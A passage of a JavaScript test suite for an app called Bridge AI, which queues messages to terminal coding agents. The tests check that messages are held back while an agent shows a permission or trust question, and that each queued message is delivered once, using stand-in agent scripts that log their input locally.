  ok(BLIND.length >= 17 && !bad.length, `a choice between a yes and a no, of a shape Bridge AI doesn't know: nothing typed, no Enter, held as one that may be asking, by the queue too (${BLIND.length} kinds of agent, ${Object.keys(UNSURE).length} shapes)`, [bad.length, bad.slice(0, 8)])
  // The same coming up as a message is typed in: no Enter.
  const during = []
  await Promise.all(Object.entries(UNSURE).flatMap(([what, l]) => BLIND.flatMap((kind) => ['Yes', TYPED[0], TYPED[3]].map(async (text) => {
    const t = live(kind, SAID['plain words'], { asks: l }), r = await why(t, kind, text, `d-${what}-${kind}-${text}`)
    if (r !== 'handed' || t.did.join() !== 'typed') during.push([what, kind, text, r, t.did])
  }))))
  ok(!during.length, 'one that comes up as the message is typed in gets no Enter either: it\'s yours, in the box', [during.length, during.slice(0, 8)])
}
{
  // Ordinary screens that look a little like one, at every agent's box, and with more under it: none holds a
  // message, before it's typed and with it typed in.
  const PLAIN = {
    ...SAID,
    'a table': ['Name        Size    Type', 'app.js      12 KB   file', 'src         -       folder'],
    'a table, its head in reverse': [lit('Name        Size    Type'), 'app.js      12 KB   file', 'src         -       folder'],
    'a checklist': ['[x] Moved the file', '[ ] Fix the import', '[ ] Run the tests'],
    'letters for what to choose': ['Two ways to do it:', '(a) keep the old name', '(b) rename it everywhere', 'Which one?'],
    'letters in a line': ['We can (a) keep it or (b) rename it. Which one?'],
    'ends in (yes/no)': ['Shall I remove the old folder? (yes/no)'],
    'ends in （是/否）': ['要删除旧文件夹吗？（是/否）'],
    'quotes "Ok to proceed? (y)"': ['npx asks "Ok to proceed? (y)"', 'Answer it with y.'],
    'a change in colour': ['\x1b[0;48;5;22m+ const a = 1\x1b[0m', '\x1b[0;48;5;52m- const a = 2\x1b[0m', '  const b = 3'],
    'one line in colour': ['  const b = 3', '\x1b[0;48;5;22m  const a = 1\x1b[0m', '  const c = 4'],
    'code in reverse': [`Run ${lit('npm test')} to check it.`],
    'a heading in reverse': [lit(' Summary '), ' Moved the file.', ' Fixed the import.'],
    'steps by number': ['1. Moved the file', '2. Fixed the import', '3. Ran the tests'],
    'a command it ran': ['❯ npm test', '  42 passed'],
    'a quote': ['> the old name', '  is kept'],
    'keys it tells of': ['In the picker, use ↑/↓ to move, Enter to select and Esc to cancel; I added a test for each of those.'],
    'a dialog it drew': ['┌──────────────────────────┐', '│  Delete this file?       │', '│   [ Cancel ]  [ Delete ] │', '└──────────────────────────┘', 'That is how it looks now, with Cancel first.'],
    'a menu it drew': ['The menu now shows:', '  ❯ Open', '    Rename', '    Delete', 'Arrow keys move in it.'],
    'log lines': ['[info] server started (3000)', '[warn] no cache found (a/b)', 'Listening on http://localhost:3000 (y)'],
    'links': ['See <Dialog> and <Button> in src/ui.jsx [docs] [api]'],
  }
  // What it ran, or built, shown at the end of its reply, right over its box.
  const LAST = {
    'a menu\'s keys': ['The footer reads:', '↑↓ navigate • ⏎ select'],
    'a menu\'s keys, in words': ['It says:', '↑/↓ move • enter select • esc cancel'],
    'a menu something it ran drew': ['? Select a framework:', '❯ Vanilla', '  Vue', '  React', '↑↓ navigate • ⏎ select'],
    'answers by letter': ['The prompt now says:', '[a]llow  [d]eny  [e]dit'],
    'buttons': ['The dialog\'s last line:', '[ OK ]  [ Cancel ]'],
    'a menu, its choices only': ['The menu:', '❯ Allow', '  Deny'],
    'a menu in Chinese': CHINESE,
    'choices in reverse': [lit('Allow once'), 'Always allow', 'Deny'],
    'a numbered list with a No': ['What I did:', '1. Moved the file', '2. No other change'],
    'code with a prompt': ['```js', 'await ask(\'Delete 12 files? (yes/no) \')', '```'],
    'a table of keys': ['Key     Does', 'enter   select', 'esc     cancel', '↑/↓     move'],
  }
  const UNDER = { '': [], 'keys under its box': ['  enter send · shift+enter newline · esc cancel'], 'a bar under it': [`${onColour(' NORMAL ')}  main  ~/code`], 'a line in brackets': ['  [claude-sonnet-5.6] [main] [12%]'] }
  // Other ways a box is drawn, than each agent's above: [kind, its lines].
  const faint = (x) => `\x1b[0;2m${x}${REST}`, across = (x, w) => `\x1b[0;48;5;236m${x.padEnd(w)}${REST}`
  const lines = (typed, w, first, next) => wrapped(typed, w - 10).map((l, i) => (i ? next : first) + l)
  const DRAWN = {
    'gemini, on a colour between half blocks': ['gemini', (W) => (x) => ['▄'.repeat(W), ...(x ? lines(x, W, ' > ', '   ') : [' > Type your message']).map((l) => across(l, W)), '▀'.repeat(W), ' ~/code   gemini-4-flash']],
    'crush, "::: " before each further line': ['crush', (W) => (x) => ['', ...(x ? lines(x, W, '  > ', '  ::: ') : [`  > ${faint('Ready?')}`]), '', '  ctrl+p commands • ctrl+c quit']],
    'goose, no sign on further lines': ['goose', (W) => (x) => ['', ...lines(x, W, '( O)> ', '')]],
    'qwen, a line in brackets': ['qwen', (W) => (x) => [RULE, ...(x ? lines(x, W, '> ', '  ') : ['>   Type your message']), RULE, '[qwen3-max] [~/code]']],
    'kiro, its keys at the same indent': ['kiro', (W) => (x) => ['', ...(x ? lines(x, W, '> ', '  ') : ['> ask a question… ↵']), '  /help for commands']],
    'muse, a sign and its keys': ['muse', (W) => (x) => ['', ...(x ? lines(x, W, '❯ ', '  ') : [`❯ ${faint('Type a message')}`]), '  ? for shortcuts']],
    'muse, on a colour with no sign': ['muse', (W) => (x) => ['', ...(x ? lines(x, W, '  ', '  ') : ['  Ask anything']).map((l) => across(l, W)), '  muse-2']],
    'muse, the same with nothing in it': ['muse', (W) => (x) => ['', ...(x ? lines(x, W, '  ', '  ') : ['']).map((l) => across(l, W))]],
    'muse, a bar and no edge': ['muse', (W) => (x) => ['', ...(x ? lines(x, W, '▌ ', '▌ ') : ['▌ Ask anything']), '  muse-2']],
  }
  // The list some open to finish the word being typed, under their box or over it.
  const names = (typed) => { const w = typed.trim().split(/\s+/).at(-1).replace(/[^\p{L}\p{N}]+$/u, ''); return [`${w}_app.py`, `${w}_login.py`, `tests/${w}.py`] }
  const LISTS = { '': null, 'one name': (t) => names(t).slice(0, 1), 'three names': names, 'three, one picked': (t) => names(t).map((x, i) => (i ? `  ${x}` : `❯ ${x}`)), 'three, one in reverse': (t) => names(t).map((x, i) => (i ? ` ${x} ` : lit(` ${x} `))) }
  const boxes = (W) => [...BLIND.map((kind) => [kind, kind, boxesAt(W)[kind] || boxesAt(W).gemini]), ...Object.entries(DRAWN).map(([what, [kind, draw]]) => [what, kind, draw(W)])]
  const bad = []
  let n = 0, known = 0
  const at = (kind, reply, W, draw, foot, typed, over = []) => ['an earlier line', '', ...reply.flatMap((l) => (l.includes('\x1b') ? [l] : wrapped(l, W - 4))), ...(kind === 'aider' ? [] : ['']), ...over, ...draw(typed), ...foot].join('\r\n')
  for (const [what, reply] of Object.entries({ ...PLAIN, ...LAST })) for (const W of [92, 44]) for (const [name, kind, draw] of boxes(W)) for (const [more, foot] of Object.entries(UNDER)) {
    // (A box that isn't known for one, under words that ask: held as before, by the questions Bridge AI knows.)
    if (asking(kind, at(kind, reply, W, draw, foot, ''))) { known++; if (!/^muse,/.test(name)) bad.push([what, name, W, more, 'nothing typed']); continue }
    for (const typed of ['', ...TYPED, ...LIKE_ONE]) {
      n++
      const w = waitsFor(kind, at(kind, reply, W, draw, foot, typed), typed || null)
      if (w) bad.push([what, name, W, more, typed.slice(0, 20), w])
    }
    if (more || (what !== 'plain words' && !(what in LAST))) continue
    for (const typed of ['fix the failing test', 'look at @src/app', '/mod']) for (const [list, of] of Object.entries(LISTS)) for (const over of of ? [false, true] : [false]) {
      n++
      const l = of ? of(typed).map((x) => `${' '.repeat(6)}${x}`) : [], s = over ? at(kind, reply, W, draw, foot, typed, l) : `${at(kind, reply, W, draw, foot, typed)}${l.length ? `\r\n${l.join('\r\n')}` : ''}`
      const w = waitsFor(kind, s, typed)
      if (w) bad.push([what, name, W, `a list, ${list}${over ? ', over it' : ''}`, typed, w])
    }
  }
  ok(!bad.length, `what an agent says in ordinary work, at its box, holds nothing: nor what it ran, a line of its state, or a list that finishes a word (${n} screens)`, [bad.length, bad.slice(0, 8), known])
}

// ---------- what waits, and for which conversation ----------
{
  // (In a process of its own, as the queue keeps what waits in Bridge AI's data folder.)
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'bridge-held-'))
  const steps = `
    const Q = await import(${JSON.stringify(pathToFileURL(path.join(TEST, '..', 'server', 'queue.js')).href)}), fs = await import('node:fs')
    const out = {}, a = { paneId: 'p1', kind: 'grok', status: 'idle' }, box = ${JSON.stringify(BOX.join('\r\n'))}, wait = (ms) => new Promise((r) => setTimeout(r, ms))
    const pass = async (began, { screen = box, agent = a, fail = null } = {}) => { const went = []; for (const at = Date.now(); Date.now() - at < 700;) { await Q.deliver([{ ...agent }], async (_p, text, _a, x) => { if (fail) throw fail; went.push([text, !!x.typed]) }, async () => screen, () => began); await wait(100) } return went }
    const here = () => (Q.all().p1 || []).map((x) => [x.text, x.past ? 'back' : x.failed || x.why || 'waits'])
    // (20 seconds on, for what waits for its agent's log.)
    const later = () => { const now = Date.now; Date.now = () => now() + 20_000 }
    if (process.argv[1] === 'after') {
      out.known = ['sent-1', 'sent-2'].map((c) => !!Q.cutOff(c)); out.soon = await pass(0); later(); out.went = await pass(0)
      Q.add('p2', 'sent once', { cid: 'sent-1', now: true }); a.paneId = 'p2'; out.sent = await pass(0)
      const looks = async (started) => { await Q.deliver([{ ...a, paneId: 't4' }], async () => { throw new Error('typed in') }, async () => box, () => 0, () => started); return Q.all().t4.map((x) => [x.text, x.handed ? 'in its box' : x.failed || 'waits'].join()) }
      out.kept = [await looks(1), await looks(Date.now())]
      console.log(JSON.stringify(out)); process.exit(0)
    }
    Q.add('p1', 'delete the old backups', { now: true }); await wait(20)
    const began = Date.now(); await wait(20)
    Q.add('p1', 'hello', { now: true })
    out.other = { went: await pass(began), left: here(), waits: Q.waits('p1') }
    const it = Q.all().p1.find((x) => x.past)
    out.again = (Q.edit('p1', it.id, { text: it.text }), Q.edit('p1', it.id, { now: true }), { went: await pass(began), left: here() })
    Q.add('p1', '/clear', { now: true }); await wait(5); const next = Q.add('p1', 'the next one'); Q.edit('p1', next.id, {})
    const clear = Q.all().p1[0].text; out.clear = { clear, went: (await pass(0)).map((x) => x[0]) }
    out.clear.then = { state: here(), went: (Q.edit('p1', next.id, { now: true }), (await pass(Date.now())).map((x) => x[0])) }
    // (Where nothing but Bridge AI knows it: begun there, and started again in another pane, in its conversation and not.)
    const held = (p, t) => (Q.add(p, t), Q.edit(p, Q.all()[p].at(-1).id, { now: true }))
    const gone = async (p) => { const g = []; for (const at = Date.now(); Date.now() - at < 700;) { await Q.deliver([{ ...a, paneId: p }], async (_p, t) => { g.push(t) }, async () => box); await wait(100) } return [g, (Q.all()[p] || []).map((x) => !!x.past)] }
    held('p3', 'before'); await wait(5); Q.begins('p3'); out.begun = await gone('p3')
    held('p4', 'moved'); await wait(5); Q.follow('p4', 'p5'); out.moved = await gone('p5')
    held('p6', 'moved'); await wait(5); Q.follow('p6', 'p7', { over: true }); out.over = await gone('p7')
    // What a try ends in: held for what it saw, handed over, not to be cleared, or no word of what came of it.
    const fail = (code, more = {}) => Object.assign(new Error('said ' + code), { code, ...more })
    const tries = async (p, e, ms = 1500) => { let n = 0; for (const at = Date.now(); Date.now() - at < ms;) { await Q.deliver([{ ...a, paneId: p }], async (_p, t, _a, x) => { n++; if (t === 'one') { Q.typing({ it: x }); throw e } }, async () => box); await wait(50) } return [n, (Q.all()[p] || []).map((x) => [x.text, x.failed || x.why || 'waits', Object.keys(x).filter((k) => ['typed', 'since'].includes(k)).length].join())] }
    held('t1', 'one'); Q.add('t1', 'two'); out.handed = [await tries('t1', fail('handed'), 4000), (Q.delivered().t1 || []).length]
    Q.add('t1', 'three', { now: true }); out.behind = await tries('t1', fail('handed'), 1000)
    try { Q.edit('t1', Q.all().t1.find((x) => x.handed).id, { now: true }); out.edit = 'sent again' } catch (e) { out.edit = e.code }
    out.sent = [Q.handedGone('t1').map((x) => x.text), (await gone('t1'))[0]]
    held('t2', 'one'); out.full = await tries('t2', fail('not_cleared'))
    held('t3', 'one'); out.lost = await tries('t3', new Error('no answer'))
    Q.add('t4', 'next', { now: true }); Q.handed('t4', 'as written', 'in its box', 'person'); out.said = [Q.all().t4.map((x) => [x.text, !!x.handed, x.failed, x.origin].join()), (await gone('t4'))[0], Q.waits('t4')]
    // (Held first for what its screen said, then typed in with no answer to its Enter.)
    held('t5', 'one'); await tries('t5', Object.assign(fail('not_at_prompt'), { reason: 'it asks' }), 600); out.twice = await tries('t5', new Error('no answer'))
    held('t6', 'one'); await tries('t6', Object.assign(fail('not_at_prompt'), { reason: 'covered', put: { at: 5, n: 3 } }), 600); await tries('t6', Object.assign(fail('not_at_prompt'), { reason: 'covered' }), 600)
    out.put = [Q.held('t6', Q.all().t6[0].id).put, 'put' in Q.all().t6[0]]
    Q.typing({ cid: 'sent-1' }); out.here = [!!Q.cutOff('sent-1'), Q.recall('sent-1')]; Q.typing({ cid: 'sent-2' }); Q.remember('sent-2', { ok: true })
    Q.add('p1', 'typed once', { now: true }); await pass(0, { fail: Object.assign(new Error('x'), { code: 'not_at_prompt', reason: 'it asks' }) })
    out.held = here()
    out.stuck = { now: Q.stuck([a]).length, working: Q.stuck([{ ...a, status: 'working' }]).length }
    await wait(1000); const s = Q.stuck([a])[0]; out.stuck.later = s && [s.text, s.why, s.back, Q.tell(s), Q.tell(s)]
    Q.edit('p1', Q.all().p1[0].id, { now: true }); Q.typing({ it: Q.held('p1', Q.all().p1[0].id) })
    console.log(JSON.stringify(out)); process.exit(0)`
  const run = (...more) => { try { return JSON.parse(execFileSync(process.execPath, ['--input-type=module', '-e', steps, ...more], { env: { ...process.env, HOME: home, BRIDGE_HOME: path.join(home, 'data'), BRIDGE_STUCK_MS: '900' }, encoding: 'utf8', timeout: 60000 }).trim().split('\n').at(-1)) } catch (e) { return { error: String(e.stderr || e.message).slice(0, 800) } } }
  const one = run()
  ok(one.other?.went.map((x) => x[0]).join() === 'hello' && one.other.left.length === 1 && one.other.left[0][0] === 'delete the old backups' && one.other.left[0][1] === 'back' && one.other.waits === false, 'one written for a conversation that\'s over by the time its agent is free comes back to you, and holds up nothing', one)
  ok(one.again?.went.map((x) => x[0]).join() === 'delete the old backups' && !one.again.left.length, 'and goes to the new one once you say so', one.again)
  ok(one.clear?.clear === '/clear' && one.clear.went.join() === '/clear' && one.clear.then.went.join() === 'the next one', 'one written after a /clear that waits with it is for the conversation that begins', one.clear)
  ok(JSON.stringify([one.begun, one.moved, one.over]) === JSON.stringify([[[], [true]], [['moved'], []], [[], [true]]]), 'so does one for an agent Bridge AI began a new one in, or started again without its conversation; started again in it, it goes in', [one.begun, one.moved, one.over])
  ok(one.held?.[0]?.[1] === 'it asks' && one.stuck.now === 0 && one.stuck.working === 0 && JSON.stringify(one.stuck.later) === JSON.stringify(['typed once', 'it asks', false, true, false]), 'one held is said to wait for you after a while, once, and not while its agent works', one)
  ok(JSON.stringify([one.handed, one.behind, one.edit]) === JSON.stringify([[[1, ['one,said handed,0', 'two,waits,0']], 0], [0, ['three,waits,0', 'one,said handed,0', 'two,waits,0']], 'handed']), 'one left in its agent\'s box is typed in once, never again, and nothing goes in behind it, Send now neither', [one.handed, one.behind, one.edit])
  ok(JSON.stringify(one.sent) === JSON.stringify([['one'], ['three']]), 'sent from there, it\'s out of the line, and the next goes in', one.sent)
  ok(JSON.stringify(one.full) === JSON.stringify([1, ['one,said not_cleared,0']]), 'one that what\'s in the box doesn\'t make room for is tried once, and says so, not tried for ever', one.full)
  ok(JSON.stringify(one.lost) === JSON.stringify([1, ['one,waits,0']]), 'one that ended with no word of whether it was typed in isn\'t tried again before its agent\'s log can say', one.lost)
  ok(JSON.stringify([one.said, one.here]) === JSON.stringify([[['as written,true,in its box,person', 'next,false,,'], [], true], [false, null]]), 'so is one sent straight to it, with whose it is, before what waited there', [one.said, one.here])
  ok(JSON.stringify(one.twice) === JSON.stringify([1, ['one,it asks,0']]), 'one that was held for a question first, then typed in with no answer to its Enter, isn\'t typed in again', one.twice)
  ok(JSON.stringify(one.put) === JSON.stringify([{ at: 5, n: 3 }, false]), 'one covered once it was typed in is known as that for the next tries', one.put)
  const two = run('after')
  ok(JSON.stringify(two.kept) === JSON.stringify([['as written,in its box', 'next,waits'], ['as written,Not sent: Grok Build was started again. Send it again if it should still go.', 'next,waits']]), 'one left in its agent\'s box is still said after Bridge AI starts again; its agent started again, with a box of its own, it\'s yours to send again', two.kept)
  ok(JSON.stringify({ ...two, kept: 0 }) === JSON.stringify({ known: [true, false], soon: [], went: [['typed once', true]], sent: [['sent once', true]], kept: 0 }), 'Bridge AI stopped as one was being typed in, from the queue or straight from Chat and sent again by a phone: known as that when it\'s opened again, and left a moment for the agent\'s log', two)
  fs.rmSync(home, { recursive: true, force: true })
}

// ---------- a server, with agents that ask ----------
// (With the app's window, and a relay for a phone.)
const relay = await startRelay('message-held')
const kit = await startKit('message-held', { window: true, config: { home: { on: true }, moreModels: true, keepAgents: true, chief: { kind: 'copilot' } }, env: ({ data }) => { fs.writeFileSync(path.join(data, 'relay.json'), JSON.stringify(relay.relayFile)); return { BRIDGE_STUCK_MS: '8000', BRIDGE_LINK_PING_MS: '1500', BRIDGE_TEST_LATE_ENTER: path.join(data, '..', 'late-enter'), BRIDGE_TEST_TOLD: path.join(data, '..', 'told.log'), NODE_OPTIONS: ['late-enter.mjs', 'told.mjs'].map((f) => `--import=${pathToFileURL(path.join(TEST, 'stand-ins', f)).href}`).join(' ') } } })
const phones = []
// A phone paired through the relay: what it's answered, by status and JSON.
async function phone(name) {
  const c = await linkAs(relay.url, { code: (await kit.api('/relay/pair', {})).pairing.code, name, about: { name } })
  if (!c.deviceId) throw new Error(`${name} didn't pair`)
  phones.push(c)
  let ids = 1000
  const ask = async (m, u, body) => {
    const id = ids++
    await c.send(K.REQ, id, { m, u, h: [['content-type', 'application/json']], body: !!body })
    if (body) { await c.send(K.BODY, id, new TextEncoder().encode(JSON.stringify(body))); await c.send(K.END, id) }
    let status = null, out = ''
    for (;;) {
      const x = await c.next(15000)
      if (x.id !== id) continue
      if (x.kind === K.HEAD) status = json(x.body).s
      else if (x.kind === K.BODY) out += asText(x.body)
      else if (x.kind === K.ERR) return { status: 0, json: { error: asText(x.body) } }
      else if (x.kind === K.END) { let j = null; try { j = JSON.parse(out) } catch { /* not JSON */ } return { status, json: j } }
    }
  }
  await ask('GET', '/api/version')
  return { id: c.deviceId, ask }
}
// One free at its box, that asks as the first thing's pasted: what was typed is still in its box after. In Chief of
// Staff's folder it asks at each message with [asks] in it, with buttons, which its state doesn't show, and works a
// while on an answer and on a message.
const lateAgent = (log) => `const fs=require('fs'),path=require('path');if(process.argv.includes('--version')){console.log('0.50.0');process.exit(0)}
const who=path.basename(process.argv[1]),put=(x)=>fs.appendFileSync(${JSON.stringify(log)},JSON.stringify({who,cwd:path.basename(process.cwd()),...x})+'\\n'),E='─'.repeat(70)
const C=path.basename(process.cwd())==='chief';let on=false,had=false,busy=false,buf='',said=C?'Ready.':'Shall I remove it? (y/n)';const Q=C?${JSON.stringify(['  Remove the branch?', '', '  [ Yes ]   [ No ]'])}:${JSON.stringify(NUMBERED)}
const work=()=>{if(C){busy=true;setTimeout(()=>{busy=false;draw()},4000)}}
const draw=()=>process.stdout.write('\\x1b[2J\\x1b[H'+['● '+said,'',...(on?Q:[...(busy?['∙ Thinking (Esc to interrupt)']:[]),E,'❯ '+(buf||'Type @ to mention files, / for commands'),E,' Shift+Tab cycle mode'])].join('\\r\\n'))
if(process.stdin.isTTY)process.stdin.setRawMode(true)
process.stdin.on('data',(d)=>{const s=String(d).replace(/\\x1b\\[200~([^]*?)\\x1b\\[201~/g,(m,t)=>t.replace(/\\r/g,'\\n')).replace(/\\x1b\\r|\\x1b\\[13;2u/g,'\\n')
if(on){if(s==='3'||s==='\\x1b'||/\\r/.test(s)){on=false;put({chose:s==='3'?'No':'Allow once'});work()}return draw()}
for(const ch of s){if(ch==='\\r'){if(buf.trim()){put({message:buf});said='Right.';if(C)had=false;work()}buf=''}else if(ch==='\\x7f')buf=buf.slice(0,-1);else buf+=ch}
if(!had&&(C?buf.includes('[asks]'):buf)){had=true;on=true}draw()})
draw();setInterval(()=>{},1<<30)`
// One free at its box, that asks as Bridge AI is about to press Enter on what it typed there (late-enter.mjs). At the bottom of its
// terminal, as under a conversation.
const lastMoment = (log, now) => `const fs=require('fs'),path=require('path');if(process.argv.includes('--version')){console.log('2.1.312 (Claude Code)');process.exit(0)}
const who=path.basename(process.argv[1]),put=(x)=>fs.appendFileSync(${JSON.stringify(log)},JSON.stringify({who,cwd:path.basename(process.cwd()),...x})+'\\n'),E='─'.repeat(70)
let on=false,buf='',said='Ready.';const Q=${JSON.stringify([RULE, ...NUMBERED])}
const draw=()=>process.stdout.write('\\x1b[2J\\x1b[H'+'\\r\\n'.repeat((process.stdout.rows||24)-14)+['⏺ '+said,'',...(on?Q:[E,'❯ '+buf+'\\x1b[7m \\x1b[27m',E,'  ? for shortcuts'])].join('\\r\\n'))
if(process.stdin.isTTY)process.stdin.setRawMode(true)
process.stdin.on('data',(d)=>{const s=String(d).replace(/\\x1b\\[20[01]~/g,'')
if(on){if(s==='3'||/\\r/.test(s)){on=false;put({chose:s==='3'?'No':'Allow once'})}return draw()}
for(const ch of s){if(ch==='\\r'){if(buf.trim()){put({message:buf});said='Right.'}buf=''}else if(ch==='\\x7f')buf=buf.slice(0,-1);else buf+=ch}draw()})
setInterval(()=>{if(!on&&buf&&fs.existsSync(${JSON.stringify(now)})){fs.rmSync(${JSON.stringify(now)});on=true;draw()}},10);draw()`
const lateEnter = path.join(kit.data, '..', 'late-enter')
const log = path.join(kit.home, 'typed.log')
const all = (cwd) => { try { return fs.readFileSync(log, 'utf8').trim().split('\n').map((l) => JSON.parse(l)).filter((x) => x.cwd === cwd) } catch { return [] } }
const toldOf = () => { try { return fs.readFileSync(path.join(kit.data, '..', 'told.log'), 'utf8').trim().split('\n').map((l) => JSON.parse(l)) } catch { return [] } }
const TRUST = ['  Do you trust the files in this folder?', '', '  ● 1. Trust folder', '    2. Trust parent folder', '    3. No, exit (esc)']
kit.program('gemini', askingAgent(log))
kit.program('goose', askingAgent(log, ['◆  Goose would like to call the above tool, do you allow?', '│  ● Allow (Allow the tool call once)', '│  ○ Always Allow', '│  ○ Deny', '└']))
kit.program('amp', askingAgent(log, TRUST))
kit.program('grok', askingAgent(log, ['  ' + CMD, ...CHINESE]))
kit.program('kimi', askingAgent(log, ['  ' + CMD, ...CHINESE]))
kit.program('copilot', lateAgent(log))
for (const p of ['auggie', 'claude']) kit.program(p, lastMoment(log, `${lateEnter}.now`))
// (Crush's as it draws it, over its chat, with more of that and its box under it than its last lines.)
kit.program('crush', askingAgent(log, [...ASKS.crush, ...Array.from({ length: 12 }, (_, i) => `  the chat behind it, line ${i}`), ...boxesAt(92).crush('')]))
kit.program('agy', fs.readFileSync(path.join(TEST, 'stand-ins', 'agent-tui.cjs'), 'utf8'))
const { b, which } = await browser()
try {
  await kit.api('/setup', { name: 'Tester' }); await kit.api('/agents/catalog')
  const of = async (paneId) => ((await kit.api('/fleet?all=1')).agents || []).find((a) => a.paneId === paneId)
  const start = async (kind, name, more = {}) => {
    const cwd = path.join(kit.home, 'code', name); fs.mkdirSync(cwd, { recursive: true })
    const a = await kit.api('/agents/launch', { kind, cwd, label: name, newSpace: name, ...more })
    const waits = !!(await until(async () => (await of(a.paneId))?.status === 'blocked', 20000, 200))
    return { paneId: a.paneId, waits, P: encodeURIComponent(a.paneId), got: () => all(name) }
  }
  const queueOf = async (paneId) => (await kit.api('/fleet?all=1')).queue?.[paneId] || []
  for (const kind of ['gemini', 'goose']) {
    const a = await start(kind, `${kind}-ways`)
    const r = await kit.api(`/agents/${a.P}/prompt`, { text: 'No, stop' })
    const now = await kit.api(`/agents/${a.P}/steer`, { text: 'Look at the tests first' })
    await kit.api(`/agents/${a.P}/queue`, { text: 'Then the docs' })
    await sleep(4500) // (past the queue's own wait before it sends to one that's free)
    ok(a.waits && r.queued && r.reason === 'a question is waiting for your answer' && now.queued && now.reason === r.reason && !a.got().length && (await queueOf(a.paneId)).length === 3, `${kind} waits on a permission: a message, Send now and a queued one are all held, nothing reaches it, and it says why`, { waits: a.waits, r, now, got: a.got(), queue: await queueOf(a.paneId) })
    await kit.api(`/panes/${a.P}/keys`, { keys: ['esc'] })
    await until(async () => a.got().filter((x) => x.message).length === 3, 40000, 300)
    const got = a.got()
    ok(got.find((x) => x.chose)?.chose === 'No' && JSON.stringify(got.filter((x) => x.message).map((x) => x.message)) === JSON.stringify(['Look at the tests first', 'No, stop', 'Then the docs']) && !(await queueOf(a.paneId)).length, `${kind}, once it's answered (No, by you): each goes in, whole and once, Send now first`, got)
  }
  {
    // One that takes its first message typed in, and asks about its folder as it starts.
    const a = await start('amp', 'amp-first', { prompt: 'Fix the login page' })
    const q = await until(async () => { const l = await queueOf(a.paneId); return l.length ? l : null }, 15000, 300)
    ok(a.waits && q?.[0]?.text === 'Fix the login page' && !a.got().length, 'a first message isn\'t typed into what an agent asks as it starts (its folder\'s trust): it waits with the messages held for it', { q, got: a.got() })
    await kit.api(`/panes/${a.P}/keys`, { keys: ['1'] })
    await until(async () => a.got().some((x) => x.message), 20000, 300)
    ok(a.got().filter((x) => x.message).length === 1 && a.got().find((x) => x.message).message === 'Fix the login page', 'and goes in once that\'s answered', a.got())
  }

  {
    // A question that comes up as it's typed in: the message is yours, in the box. You answer, and press Enter there.
    const cwd = path.join(kit.home, 'code', 'late'); fs.mkdirSync(cwd, { recursive: true })
    const { paneId } = await kit.api('/agents/launch', { kind: 'copilot', cwd, label: 'late', newSpace: 'late' }), P = encodeURIComponent(paneId)
    await until(async () => (await of(paneId))?.status === 'idle', 20000, 200); await sleep(1500)
    const line = 'This message should be in GitHub Copilot CLI\'s box, not sent. If it asks something, answer that, then press Enter there.'
    const r = await kit.api(`/agents/${P}/prompt`, { text: 'yes, remove it', cid: 'late-1' })
    const same = await kit.api(`/agents/${P}/prompt`, { text: 'yes, remove it', cid: 'late-1' }) // (a phone that didn't hear the answer)
    const held = await queueOf(paneId), sent = (await kit.api('/fleet?all=1')).delivered?.[paneId] || []
    ok(r.handed === line && !r.queued && same.handed === line && held.length === 1 && held[0].text === 'yes, remove it' && held[0].handed && held[0].failed === line && !sent.length, 'a question that comes up before its Enter: the message is in the agent\'s box and yours, kept as that, once', { r, same, held, sent })
    // Answered with Enter, on a busy computer (its screen comes late): that didn't send it. What comes next waits,
    // Send now too, and it's in Needs You. Bridge AI starts again.
    fs.writeFileSync(`${lateEnter}.read`, '')
    await kit.app(`/panes/${P}/keys`, { keys: ['enter'] })
    await sleep(1500); fs.rmSync(`${lateEnter}.read`)
    await until(async () => (await of(paneId))?.status === 'idle', 10000, 200)
    const chose = all('late').map((x) => x.chose || x.message), said = (await queueOf(paneId)).filter((x) => x.handed).length
    ok(chose.join() === 'Allow once' && said === 1, 'your Enter on its question answers that, and the message is still said to be in its box', { chose, said })
    const next = await kit.api(`/agents/${P}/prompt`, { text: 'and the docs' }), now = await kit.api(`/agents/${P}/steer`, { text: 'stop, wrong branch' })
    const again = await kit.api(`/agents/${P}/queue/${held[0]?.id}`, { now: true }, 'PATCH').then(() => 'sent again', (e) => e.message)
    const needs = await until(async () => (await kit.api('/needs-you')).items?.find((x) => x.paneId === paneId && x.held), 20000, 500)
    ok(next.queued && now.queued && again === line && needs?.text === line && needs.about === 'yes, remove it' && !all('late').some((x) => x.message), 'its question answered, nothing goes in behind it, Send now neither, it can\'t be sent again, and it\'s in Needs You', { next, now, again, needs, got: all('late') })
    // (New lines in the box, as a terminal attached to it sends them: Option+Enter, Shift+Enter, a paste of a few lines.)
    const { pass } = await asPerson(kit)(`/panes/${P}/attach-pass`, {}), ws = new WebSocket(`${kit.url.replace('http', 'ws')}/api/panes/${P}/attach`, { headers: { authorization: `Bearer ${kit.key}` } })
    await new Promise((r, no) => { ws.on('open', r); ws.on('error', no) })
    ws.send(JSON.stringify({ type: 'pass', pass }))
    for (const data of ['\x1b\r', '\x1b[13;2u', '\x1b[200~one\rtwo\x1b[201~']) { ws.send(JSON.stringify({ type: 'input', data })); await sleep(300) }
    await sleep(4500); ws.close()
    const lines = (await queueOf(paneId)).filter((x) => x.handed).length
    ok(lines === 1 && !all('late').some((x) => x.message), 'new lines typed or pasted in its box aren\'t the Enter that sends it: still said, and nothing goes in behind it', { lines, got: all('late') })
    await kit.restart(() => {}, { keep: true })
    await until(async () => (await of(paneId))?.status === 'idle', 20000, 200); await sleep(6000)
    const kept = (await queueOf(paneId)).map((x) => [x.text, !!x.handed].join()), untouched = !all('late').some((x) => x.message)
    await kit.app(`/panes/${P}/keys`, { keys: ['enter'] })
    await until(() => all('late').filter((x) => x.message).length > 2, 25000, 200)
    const got = all('late').filter((x) => x.message).map((x) => x.message)
    ok(untouched && kept.sort().join('|') === 'and the docs,false|stop, wrong branch,false|yes, remove it,true' && got.join('|') === 'yes, remove it\n\none\ntwo|stop, wrong branch|and the docs' && !(await queueOf(paneId)).length, 'the same after Bridge AI starts again; your Enter there sends it, once, and then each that waited goes in on its own', { kept, untouched, got })
    const told = toldOf().filter((n) => /yes, remove it/.test(n.body))
    ok(told.length === 1 && /^A message to .+ wasn't sent$/.test(told[0].title) && told[0].body.startsWith(line), 'and a notification says it, once: it may have been a routine\'s or a bot\'s', told)
  }
  {
    // Chief of Staff, with a program's words left in its box under a question its state doesn't show: your Enter on the
    // question doesn't make them yours, nor does the one that sends them. (stray: the panes noted as having such words.)
    const you = asPerson(kit), { paneId } = await you('/chief/launch', {}), P = encodeURIComponent(paneId)
